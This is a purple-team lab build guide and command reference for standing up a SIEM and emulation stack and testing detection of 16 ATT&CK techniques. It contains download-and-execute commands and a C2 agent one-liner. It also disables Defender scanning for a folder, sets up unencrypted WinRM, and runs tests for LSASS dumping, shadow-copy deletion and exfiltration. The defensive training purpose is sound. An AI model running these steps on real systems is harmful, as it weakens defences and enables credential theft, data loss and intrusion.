# Purple Team Lab - Build Guide
*Based on Chapter 9 (Purple Team Infrastructure) and Chapter 10 (Purple Teaming the ATT&CK Tactics)*

This guide is written as a straight-through build order. Do the phases in sequence - each one depends on the previous.

---
---

## Phase 1 - Core Logging & Detection Backbone

Everything else in this lab is worthless without this working first.

- Deploy a **SIEM**. Pick one: Wazuh (free, easiest to self-host), Elastic/ELK, or Splunk (free tier).
  - WAZUH definitely lol
- Deploy an **EDR/XDR agent** on at least one Windows test host and one Linux test host.
  - Wazuh agent is the simplest free option and pairs directly with a Wazuh SIEM.
  - We already have it lol
- Install **Sysmon** on every Windows test host.
  - Use a proven config, not the default - SwiftOnSecurity's config or Olaf Hartong's config.
  - Confirm Sysmon events are actually flowing into the SIEM before moving on.
  - We have already done it lol
- Install **Winlogbeat** (or equivalent) to ship Windows Event Logs + Sysmon logs to the SIEM.
- Build at least one working **dashboard** and one working **alert rule** in the SIEM so you know the pipeline is truly end-to-end.


**Checkpoint before moving on:** you should be able to run a command on a test host and see the resulting event appear in the SIEM within a minute or two.
  - DONE IT, WORKS FOR US!!!
---
---

## Phase 2 - Atomic Testing Layer (Atomic Red Team)

This is the basic building block - single, isolated technique tests.

- Clone the Atomic Red Team repo: `github.com/redcanaryco/atomic-red-team`
- Install the Invoke-Atomic PowerShell framework:
  ```powershell
  IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
  Install-AtomicRedTeam
  ```
- Exclude the ART install folder from AV/EDR scanning before you go further (or every test will get quarantined).
- Install the atomics test-definition folder:
  ```powershell
  IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicsfolder.ps1' -UseBasicParsing)
  Install-AtomicsFolder
  ```
- Learn the four core commands and use them in this order, every time, for every technique you test:
  1. `Invoke-AtomicTest <TechniqueID> -ShowDetails` - read what the test actually does first.
  2. `Invoke-AtomicTest <TechniqueID> -GetPrereqs` - check/install anything the test needs.
  3. `Invoke-AtomicTest <TechniqueID>` - run it.
  4. `Invoke-AtomicTest <TechniqueID> -Cleanup` - remove artifacts.
- Do **not** use the `-All` flag until you're experienced. It can break the host.
- Optional but useful: install **AtomicTestHarnesses** (`Install-Module -Name AtomicTestHarnesses -Scope CurrentUser`) - it tells you whether a test actually succeeded, not just that it ran.

**Checkpoint:** run one simple technique (e.g. T1053.005 scheduled task) manually, confirm it shows up in the SIEM as an event, then clean it up.

---
---

## Phase 3 - Automated Emulation Layer (Caldera)

This is where you move from single techniques to chained, scripted attack chains.

- Deploy the Caldera server (Docker is the easiest route).
- Deploy an agent (Sandcat / "54ndc47") onto a test Windows host.
- Confirm the agent checks in and shows as active in the Caldera GUI.
- Run a **built-in adversary profile** first (e.g. "Signed Binary Proxy Execution") against the agent as a smoke test.
- Build a **custom adversary emulation plan** based on a realistic chain, for example:
  1. Bypass UAC to elevate privileges
  2. Enumerate running processes via PowerShell
  3. Use WMI to simulate admin tasks
  4. Create a local user
  5. Delete Windows Backup / Volume Shadow Copies (simulated ransomware behavior)
- Run the operation, then pull the **Debrief report** to see results and metrics.
- Optional: add a redirector or SSH tunneling between agent and server for realism.

**Checkpoint:** you should have one full multi-step operation completed with a downloadable debrief report.

---
---

## Phase 4 - Documentation & Tracking Layer (VECTR)

VECTR is where red team activity and blue team detection outcomes get tied together and reported.

- Deploy VECTR via Docker.
- Create a **database** - one per engagement scope (e.g. "Q1 Purple Lab").
- Learn the taxonomy before building anything:
  - **Assessment Group** → container for multiple assessments
  - **Assessment** → one exercise, may contain multiple campaigns
  - **Campaign** → the actual simulation/emulation plan (set of techniques)
  - **Test Case** → a single technique (usually pulled from ATT&CK/ART)
- Import the two reference datasets under Administration:
  - MITRE ATT&CK JSON
  - ART YAML
- Build a custom campaign (e.g. Initial Access + Persistence tactics, filtered down to the ART test cases you actually plan to run).
- For each test case, fill in:
  - **Red side:** Operator Guidance or automation variables (ART automation plugs in directly here)
  - **Blue side:** which detection tech applies (SIEM/EDR), expected detection, linked SIGMA rule
- Use **CAMPAIGN ACTIONS → Build Automation Runtime** to generate a bundled `.exe` of all configured test cases (with cleanup scripts included).
- Run that executable on the test machine, generating a results JSON.
- Import that JSON back into VECTR (**CAMPAIGN ACTIONS → Import Log**).
- Manually check the SIEM/EDR for each test case and mark the outcome in VECTR: **blocked / detected / not detected** (add severity if detected, or "was it at least logged" if not).
- Generate the final Word doc report and the high-level assessment report once all test cases are documented.

**Checkpoint:** one fully documented campaign in VECTR with red automation, blue outcomes, and a generated report.

---
---

## Phase 5 - DevOps/Automation Backbone

This phase makes everything above repeatable instead of manual, one-off work.

- Deploy **GitLab** (GitLab CE via Docker is fine) as the central repo + CI/CD platform.
  - Create a project repo (e.g. sync in public SigmaHQ rules + the own custom detections).
  - Use Gitflow branching: `develop` for new work, `master` for validated/deployed rules.
  - Use **merge requests** for any change - description + assigned reviewer, every time.
  - Set up an **issue board** to track work in progress.
  - Set up **milestones** to group and time-box tasks.
  - Write a `.gitlab-ci.yml` pipeline: build/test stage (CI) → review/deploy stage (CD).
- Deploy **Terraform** to provision and tear down disposable infrastructure.
  - Use `terraform apply` to spin environments up, `terraform destroy` to tear them down - don't leave test infra running.
- Deploy **Ansible** for configuration management.
  - Linux targets: SSH key-based auth from the Ansible control host.
  - Windows targets: install PowerShell 3.0 + .NET 4.0, configure a WinRM listener.
  - Write one real playbook covering: hosts (inventory), tasks (sequential steps), roles (reusable groups of tasks), templates (dynamic config files).
- Deploy **HashiCorp Vault** (or equivalent) to store SSH keys, credentials, and secrets - don't hardcode anything.
- Deploy an **orchestrator** - Rundeck is the book's recommendation (AWX/Ansible Tower/Jenkins also work).
  - Configure jobs that call the Ansible playbooks, scripts, or API calls across mixed Windows/Linux targets.
  - Set up role-based access control and enable audit logging.

**Checkpoint:** you can provision a test host, configure it with Ansible, and tear it down - all without touching anything by hand.

---
---

## Phase 6 - Technique Coverage (Chapter 10)

For **every technique below**, do the same three-step loop:
1. **Emulate** it (ART test or Caldera plan)
2. **Detect** it (confirm a SIEM/Sigma rule fires)
3. **Document** it (log the result in VECTR, mark it on the ATT&CK Navigator)

Work through them in this order - it follows the real kill chain:

- **T1566 - Phishing** (Initial Access)
  - Emulate: run a GoPhish campaign against test users
  - Detect: email gateway logs, user-reported phishing, EDR alert on payload execution

- **T1190 - Exploit Public-Facing Application** (Initial Access)
  - Hard to emulate directly - instead, monitor the exposed app/server for post-exploitation signs (webshell execution via Sysmon process command-line detection)

- **T1059 - Command and Scripting Interpreter** (Execution)
  - Emulate: ART tests for T1059.001 (PowerShell)
  - Detect: Sysmon Event ID 1 + full command-line logging + SIEM rule on suspicious flags/encoding

- **T1053 - Scheduled Task/Job** (Persistence)
  - Emulate: ART tests for T1053.005 (Windows `schtasks`); cron/at on Linux (T1053.003/.001)
  - Detect: task creation event logging + Sysmon

- **T1547 - Boot or Logon Autostart Execution** (Persistence)
  - Emulate: ART tests for registry run keys and startup folder persistence
  - Detect: registry modification monitoring, Sysmon Event ID 13

- **T1055 - Process Injection** (Privilege Escalation / Defense Evasion)
  - Emulate: ART tests (DLL injection, process hollowing, etc.)
  - Detect: EDR behavioral detection, Sysmon Event ID 8 (CreateRemoteThread) / 10 (ProcessAccess)

- **T1218 - Signed Binary Proxy Execution** (Defense Evasion, focus on `rundll32.exe`)
  - Emulate: ART tests calling exported functions like `DLLRegisterServer`
  - Detect: Sysmon process creation + command-line parsing; cross-reference against LOLBAS project

- **T1003.001 - OS Credential Dumping: LSASS Memory** (Credential Access)
  - Emulate: ART tests (procdump, comsvcs.dll method, etc.)
  - Detect: Sysmon Event ID 10 (ProcessAccess targeting lsass.exe), EDR alerts

- **T1018 - Remote System Discovery** (Discovery)
  - Emulate: SharpHound/BloodHound collection, ADFind queries
  - Detect: AD query volume/pattern logging, LDAP telemetry

- **T1046 - Network Service Scanning** (Discovery)
  - Emulate: run nmap (or similar) from a compromised host
  - Detect: NetFlow/IDS scan-pattern detection

- **T1021 - Remote Services** (Lateral Movement - RDP/.001, SMB/.002, SSH/.004)
  - Emulate: ART tests or manual RDP/PsExec/SSH lateral movement
  - Detect: logon event correlation (Event ID 4624/4625, logon type 3/10), Sysmon

- **T1560 - Archive Collected Data** (Collection)
  - Emulate: ART tests using CLI archive tools (7zip/rar)
  - Detect: command-line monitoring + unusual archive creation paths/timing

- **T1071 - Application Layer Protocol** (Command and Control)
  - Emulate: stand up a C2 channel (e.g. Cobalt Strike Malleable C2 profile, or an open-source equivalent)
  - Detect: network IDS/hunting, JA3/TLS fingerprinting, DNS anomaly detection

- **T1041 - Exfiltration Over C2 Channel** (Exfiltration)
  - Emulate: push data out over the existing C2 channel
  - Detect: volume/burst detection on the protocol used, NetFlow analysis

- **T1567 - Exfiltration Over Web Service** (Exfiltration)
  - Emulate: rclone, OneDrive sync abuse, FileZilla/SFTP upload
  - Detect: DLP tooling, monitoring/sinkholing of cloud storage domains

- **T1490 - Inhibit System Recovery** (Impact)
  - Emulate: ART tests deleting Volume Shadow Copies / backup catalog
  - Detect: backup/VSS deletion event monitoring (e.g. Event ID 524)

**Reference material to pull detection/hardening logic from:**
- SIGMA rules: `github.com/SigmaHQ/sigma`
- MITRE CAR analytics: `car.mitre.org`
- Awesome Hardening: `github.com/decalage2/awesome-security-hardening`
- ATT&CK-to-NIST control mapping: `github.com/center-for-threat-informed-defense/attack-control-framework-mappings`
- MITRE ATT&CK Navigator (for tracking coverage visually): `mitre-attack.github.io/attack-navigator`

---
---

## Final Deliverables Checklist

- [ ] Working SIEM + Sysmon + EDR pipeline, verified end-to-end
- [ ] ART installed and at least 5 techniques manually tested and cleaned up
- [ ] One full Caldera operation run with a custom adversary profile + debrief report
- [ ] One fully documented VECTR campaign (red automation + blue outcomes + generated report)
- [ ] GitLab repo with CI/CD pipeline, Gitflow branches, and merge request history
- [ ] Terraform provisioning/destroying test infra on demand
- [ ] At least one working Ansible playbook run through Rundeck
- [ ] All 16 techniques from Chapter 10 emulated, detected, and marked on an ATT&CK Navigator layer
- [ ] Final report(s) exported from VECTR


---
---
STEPS

---
---

if needed

---
---
# Purple Team Lab 👁️ Command Reference
*Companion to `purple-team-lab-guide.md`. Copy/paste commands, in build order. Adjust IPs, hostnames, and versions to your environment.*

**Assumptions:**
- You have one Linux host (Ubuntu 22.04+) for the SIEM/DevOps stack 👁️ call it `lab-core`.
- You have one Windows 10/11 test VM 👁️ call it `lab-win`.
- Docker + Docker Compose are your deployment method wherever possible (fastest to stand up and tear down).
- Run all Linux commands as a user with `sudo` rights.

---

## Phase 1 👁️ Core Logging & Detection Backbone

### 1.1 Install Docker (on `lab-core`)
```bash
sudo apt update && sudo apt install -y ca-certificates curl gnupg
sudo install -m 0755 -d /etc/apt/keyrings
curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo gpg --dearmor -o /etc/apt/keyrings/docker.gpg
sudo chmod a+r /etc/apt/keyrings/docker.gpg
echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.gpg] https://download.docker.com/linux/ubuntu $(. /etc/os-release && echo "$VERSION_CODENAME") stable" | sudo tee /etc/apt/sources.list.d/docker.list > /dev/null
sudo apt update
sudo apt install -y docker-ce docker-ce-cli containerd.io docker-compose-plugin
sudo usermod -aG docker $USER
newgrp docker
```

### 1.2 Deploy Wazuh (SIEM + EDR in one)
```bash
curl -sO https://packages.wazuh.com/4.9/wazuh-install.sh
sudo bash wazuh-install.sh -a
```
- This installs the Wazuh indexer, manager, and dashboard in a single-node setup.
- At the end it prints the **admin password** 👁️ save it.
- Access the dashboard at: `https://<lab-core-IP>` (port 443)

### 1.3 Install the Wazuh agent on `lab-win` (run in an elevated PowerShell prompt)
```powershell
Invoke-WebRequest -Uri https://packages.wazuh.com/4.x/windows/wazuh-agent-4.9.0-1.msi -OutFile $env:tmp\wazuh-agent.msi
msiexec.exe /i $env:tmp\wazuh-agent.msi /q WAZUH_MANAGER="<lab-core-IP>" WAZUH_AGENT_NAME="lab-win"
NET START WazuhSvc
```

### 1.4 Install Sysmon on `lab-win`
```powershell
Invoke-WebRequest -Uri https://download.sysinternals.com/files/Sysmon.zip -OutFile $env:tmp\Sysmon.zip
Expand-Archive $env:tmp\Sysmon.zip -DestinationPath $env:tmp\Sysmon
Invoke-WebRequest -Uri https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml -OutFile $env:tmp\sysmonconfig.xml
& "$env:tmp\Sysmon\Sysmon64.exe" -accepteula -i "$env:tmp\sysmonconfig.xml"
```

### 1.5 Point Wazuh agent at Sysmon logs
On `lab-win`, edit `C:\Program Files (x86)\ossec-agent\ossec.conf` and add inside `<ossec_config>`:
```xml
<localfile>
  <location>Microsoft-Windows-Sysmon/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```
Then restart the agent:
```powershell
Restart-Service WazuhSvc
```

### 1.6 Verify the pipeline
On `lab-win`, generate a test event:
```powershell
whoami
```
Then in the Wazuh dashboard (`https://<lab-core-IP>`) go to **Discover** and search for `lab-win` 👁️ you should see events arriving within ~1 minute.

---

## Phase 2 👁️ Atomic Testing Layer (Atomic Red Team)

Run all of this on `lab-win`, in an **elevated** PowerShell prompt.

### 2.1 Exclude the install path from Windows Defender first
```powershell
Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"
```

### 2.2 Install Invoke-Atomic and the atomics test folder
```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1" -Force
```

### 2.3 Core workflow for any technique (example: T1053.005)
```powershell
# 1. Read what it does
Invoke-AtomicTest T1053.005 -ShowDetails

# 2. Check/install prerequisites
Invoke-AtomicTest T1053.005 -GetPrereqs

# 3. Run it
Invoke-AtomicTest T1053.005

# 4. Clean up
Invoke-AtomicTest T1053.005 -Cleanup
```

### 2.4 Optional 👁️ install AtomicTestHarnesses
```powershell
Install-Module -Name AtomicTestHarnesses -Scope CurrentUser -Force
Get-Help -Name Invoke-ATHCompiledHelp -Full
```

---

## Phase 3 👁️ Automated Emulation Layer (Caldera)

Run this on `lab-core` (or a separate Linux VM).

### 3.1 Clone and build Caldera
```bash
git clone https://github.com/mitre/caldera.git --recursive
cd caldera
sudo docker build . -t caldera:latest
sudo docker run -p 8888:8888 -p 7010:7010 -p 7011:7011/udp -p 7012:7012 --name caldera caldera:latest
```
- Dashboard: `http://<lab-core-IP>:8888`
- Default login: `red` / (password printed in the container startup log 👁️ copy it from the terminal)

### 3.2 Deploy the Sandcat agent on `lab-win`
From the Caldera GUI: **Agents → Deploy an agent → sandcat**, select the Windows/PowerShell one-liner, e.g.:
```powershell
$server="http://<lab-core-IP>:8888";$url="$server/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("platform","windows");$wc.Headers.add("file","sandcat.go");$data=$wc.DownloadData($url);get-process | ? {$_.modules.filename -like "*sandcat.exe*"} | stop-process -f;rm -force "C:\Users\Public\sandcat.exe" -ea ignore;set-content -value $data -encoding byte -path "C:\Users\Public\sandcat.exe";C:\Users\Public\sandcat.exe -server $server -group red
```
- Confirm the agent shows "trusted" under **Agents** in the GUI within ~60 seconds.

### 3.3 Run an operation
In the GUI: **Operations → Create Operation** → select your agent group → select an adversary profile (e.g. "Signed Binary Proxy Execution" to start) → **Start**.
- Review results live in the Operation view.
- Export the report: **Operation → Debrief → Download**.

### 3.4 Build a custom adversary profile
GUI path: **Adversaries → Create New** → add abilities by searching ATT&CK technique IDs (e.g. T1548.002 UAC bypass, T1057 process discovery, T1047 WMI, T1136 create local user, T1490 delete shadow copies) → save and run it the same way as 3.3.

---

## Phase 4 👁️ Documentation & Tracking Layer (VECTR)

Run this on `lab-core`.

### 4.1 Clone and deploy VECTR
```bash
git clone https://github.com/SecurityRiskAdvisors/VECTR.git
cd VECTR/docker-compose
sudo docker compose -f docker-compose.trial.yml up -d
```
- Dashboard: `https://<lab-core-IP>:8081`
- Default login is documented in the VECTR repo README (check for the current default credentials 👁️ they occasionally change).

### 4.2 First-time setup (do this in the web UI, no CLI equivalent)
1. **Create a database** 👁️ name it something like `purple-lab-2026`.
2. Go to **Administration → Import Data**:
   - Import MITRE ATT&CK: use the Enterprise ATT&CK JSON from `https://github.com/mitre/cti/raw/master/enterprise-attack/enterprise-attack.json`
   - Import ART: use the YAML export from the ART repo (`atomic-red-team/atomics/Indexes/Indexes/index.yaml` or VECTR's documented ART bundle URL 👁️ check `docs.vectr.io` for the current link).
3. **Administration → Campaign Templates → New Campaign** → select MITRE tactics (e.g. Initial Access, Persistence) → pull in matching ART test cases.
4. Create an **Assessment**, attach your campaign to it.
5. For each test case: open it, fill in Red automation variables and Blue expected detections, link a SIGMA rule if applicable.
6. **Campaign Actions → Build Automation Runtime** → download the generated `.exe`.

### 4.3 Run the generated executable on `lab-win`
```powershell
cd $env:USERPROFILE\Downloads
.\<vectr-generated-file>.exe
```
This drops PowerShell scripts + a results JSON in the same folder.

### 4.4 Import results back into VECTR
GUI: **Campaign Actions → Import Log** → upload the generated JSON.
Then manually check Wazuh for each test case's detection outcome and mark it in VECTR (blocked / detected / not detected).

### 4.5 Export the final report
GUI: **Assessment → Generate Report** (Word doc) and/or the high-level assessment report from the Assessment page.

---

## Phase 5 👁️ DevOps/Automation Backbone

Run this on `lab-core`.

### 5.1 Deploy GitLab CE
```bash
sudo docker run --detach \
  --hostname gitlab.lab.local \
  --publish 8443:443 --publish 8080:80 --publish 2222:22 \
  --name gitlab \
  --restart always \
  --volume gitlab-config:/etc/gitlab \
  --volume gitlab-logs:/var/log/gitlab \
  --volume gitlab-data:/var/opt/gitlab \
  gitlab/gitlab-ce:latest
```
- Wait ~5 minutes for it to initialize, then get the initial root password:
```bash
sudo docker exec -it gitlab grep 'Password:' /etc/gitlab/initial_root_password
```
- Dashboard: `http://<lab-core-IP>:8080`

### 5.2 Create your first repo and pipeline
In the GitLab UI: **New Project** → name it `detection-rules` → clone it locally:
```bash
git clone http://<lab-core-IP>:8080/root/detection-rules.git
cd detection-rules
git checkout -b develop
mkdir sigma-rules
curl -o sigma-rules/README.md https://raw.githubusercontent.com/SigmaHQ/sigma/master/README.md
git add .
git commit -m "Initial commit: seed sigma rules folder"
git push -u origin develop
```

### 5.3 Add a basic `.gitlab-ci.yml`
```yaml
stages:
  - validate
  - deploy

validate_rules:
  stage: validate
  script:
    - echo "Validating Sigma rule syntax..."
    - find sigma-rules -name "*.yml" -exec echo {} \;

deploy_rules:
  stage: deploy
  script:
    - echo "Deploying validated rules to SIEM (placeholder step)"
  only:
    - master
```
```bash
git add .gitlab-ci.yml
git commit -m "Add CI/CD pipeline"
git push
```
Then open a **Merge Request** from `develop` into `master` in the GitLab UI to see the pipeline run.

### 5.4 Install Terraform
```bash
wget -O- https://apt.releases.hashicorp.com/gpg | sudo gpg --dearmor -o /usr/share/keyrings/hashicorp-archive-keyring.gpg
echo "deb [signed-by=/usr/share/keyrings/hashicorp-archive-keyring.gpg] https://apt.releases.hashicorp.com $(lsb_release -cs) main" | sudo tee /etc/apt/sources.list.d/hashicorp.list
sudo apt update && sudo apt install -y terraform
terraform -version
```

### 5.5 Minimal Terraform example (local Docker provider 👁️ safe to test with, no cloud cost)
```bash
mkdir ~/tf-lab && cd ~/tf-lab
cat > main.tf << 'EOF'
terraform {
  required_providers {
    docker = {
      source  = "kreuzwerker/docker"
      version = "~> 3.0"
    }
  }
}

provider "docker" {}

resource "docker_image" "test_target" {
  name = "ubuntu:22.04"
}

resource "docker_container" "test_target" {
  name  = "tf-test-target"
  image = docker_image.test_target.image_id
  command = ["sleep", "infinity"]
}
EOF

terraform init
terraform apply -auto-approve
# ... use the host for testing ...
terraform destroy -auto-approve
```

### 5.6 Install Ansible
```bash
sudo apt update && sudo apt install -y ansible sshpass
ansible --version
```

### 5.7 Set up SSH key auth for a Linux target
```bash
ssh-keygen -t ed25519 -f ~/.ssh/lab_ansible -N ""
ssh-copy-id -i ~/.ssh/lab_ansible.pub user@<linux-target-IP>
```

### 5.8 Set up WinRM on `lab-win` (run in elevated PowerShell on lab-win)
```powershell
winrm quickconfig -q
winrm set winrm/config/service/auth '@{Basic="true"}'
winrm set winrm/config/service '@{AllowUnencrypted="true"}'
netsh advfirewall firewall add rule name="WinRM" dir=in localport=5985 protocol=TCP action=allow
```

### 5.9 Ansible inventory + playbook
```bash
mkdir ~/ansible-lab && cd ~/ansible-lab
cat > inventory.ini << 'EOF'
[linux_targets]
lab-linux ansible_host=<linux-target-IP> ansible_user=user ansible_ssh_private_key_file=~/.ssh/lab_ansible

[windows_targets]
lab-win ansible_host=<lab-win-IP> ansible_user=Administrator ansible_password=<password> ansible_connection=winrm ansible_winrm_transport=basic ansible_port=5985
EOF

cat > playbook.yml << 'EOF'
- name: Basic Linux config check
  hosts: linux_targets
  tasks:
    - name: Ensure a marker file exists
      copy:
        content: "Ansible was here\n"
        dest: /tmp/ansible-marker.txt

- name: Basic Windows config check
  hosts: windows_targets
  tasks:
    - name: Ensure a marker file exists
      win_copy:
        content: "Ansible was here\n"
        dest: C:\ansible-marker.txt
EOF

ansible-playbook -i inventory.ini playbook.yml
```

### 5.10 Deploy HashiCorp Vault
```bash
sudo docker run -d --cap-add=IPC_LOCK -p 8200:8200 \
  --name vault \
  -e 'VAULT_DEV_ROOT_TOKEN_ID=lab-root-token' \
  hashicorp/vault:latest
```
- UI: `http://<lab-core-IP>:8200` (login with token `lab-root-token`)
- This is dev mode only 👁️ fine for a lab, not for anything real.

### 5.11 Deploy Rundeck
```bash
sudo docker run -d --name rundeck -p 4440:4440 \
  -e RUNDECK_GRAILS_URL=http://<lab-core-IP>:4440 \
  rundeck/rundeck:latest
```
- Dashboard: `http://<lab-core-IP>:4440` (default login `admin` / `admin` 👁️ change immediately)
- In the UI: **New Project** → add a **Job** → Workflow step type **Script** → paste in a call to your Ansible playbook or an ART `Invoke-AtomicTest` command, e.g.:
```bash
ansible-playbook -i /home/user/ansible-lab/inventory.ini /home/user/ansible-lab/playbook.yml
```

---

## Phase 6 👁️ Technique Emulation Commands

Run these on `lab-win` in an elevated PowerShell prompt with the ART module already imported (see 2.2). Each follows: ShowDetails → GetPrereqs → run → Cleanup. Only the run command is shown below for brevity 👁️ always run `-GetPrereqs` first.

```powershell
# T1566 Phishing 👁️ handled via GoPhish, not ART. See GoPhish docs separately.

# T1059.001 Command and Scripting Interpreter (PowerShell)
Invoke-AtomicTest T1059.001 -TestNumbers 3

# T1053.005 Scheduled Task
Invoke-AtomicTest T1053.005

# T1547.001 Registry Run Keys / Startup Folder
Invoke-AtomicTest T1547.001

# T1055 Process Injection (pick a specific test number after reviewing -ShowDetails)
Invoke-AtomicTest T1055 -TestNumbers 1

# T1218.011 Rundll32 (Signed Binary Proxy Execution)
Invoke-AtomicTest T1218.011

# T1003.001 LSASS Memory Dumping
Invoke-AtomicTest T1003.001

# T1018 Remote System Discovery
Invoke-AtomicTest T1018

# T1046 Network Service Scanning
Invoke-AtomicTest T1046

# T1021.002 SMB/Windows Admin Shares
Invoke-AtomicTest T1021.002

# T1560.001 Archive Collected Data
Invoke-AtomicTest T1560.001

# T1490 Inhibit System Recovery (delete shadow copies 👁️ CAUTION, test VM only)
Invoke-AtomicTest T1490

# Clean up everything you ran, one at a time
Invoke-AtomicTest <TechniqueID> -Cleanup
```

For **T1046** discovery from a Linux attacker box instead:
```bash
sudo apt install -y nmap
nmap -sV -Pn <lab-win-IP>
```

For **T1071 / T1041 (C2 + exfil)**, this requires a full C2 framework (e.g. Sliver 👁️ open source, no license needed):
```bash
curl https://sliver.sh/install | sudo bash
sliver
```
Then follow Sliver's own documentation to generate an implant, catch a session, and issue commands/exfil test files 👁️ this is a separate mini-project, not a single command.

For **T1567 exfiltration over web service** (rclone example):
```powershell
Invoke-WebRequest -Uri https://downloads.rclone.org/rclone-current-windows-amd64.zip -OutFile $env:tmp\rclone.zip
Expand-Archive $env:tmp\rclone.zip -DestinationPath $env:tmp\rclone
# then configure a remote (e.g. a test cloud storage account) with:
# .\rclone.exe config
```

---

## After Every Technique 👁️ Verification Loop

1. Open Wazuh dashboard → **Discover** → filter by `agent.name: lab-win` and the relevant time window.
2. Confirm the expected event/alert fired. If not, that's your detection gap 👁️ write or import a Sigma rule for it.
3. Log the outcome in VECTR against the matching test case.
4. Mark the technique as covered on your MITRE ATT&CK Navigator layer (`mitre-attack.github.io/attack-navigator`).
5. Run the `-Cleanup` flag (ART) or equivalent so the host is reset before the next test.
